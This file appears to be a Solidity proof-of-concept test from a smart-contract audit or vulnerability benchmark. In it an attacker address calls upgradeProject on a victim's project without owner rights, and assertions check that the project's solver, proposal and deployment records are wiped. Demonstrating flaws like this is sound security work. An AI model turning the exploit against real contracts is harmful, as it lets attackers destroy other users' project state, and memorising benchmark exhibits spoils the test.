// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_270_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _setupVictimProject(bytes32 pid) internal {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("victim-project-l05");
        _setupVictimProject(pid);

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertGt(beforeIds.length, 0, "victim project setup failed");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "unauthorized upgradeProject bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "proposedSolverAddr not reset");
        assertEq(proposalId, bytes32(0), "requestProposalID not reset");
        assertEq(afterIds.length, 0, "requestDeploymentID/deployment list not reset");
    }
}
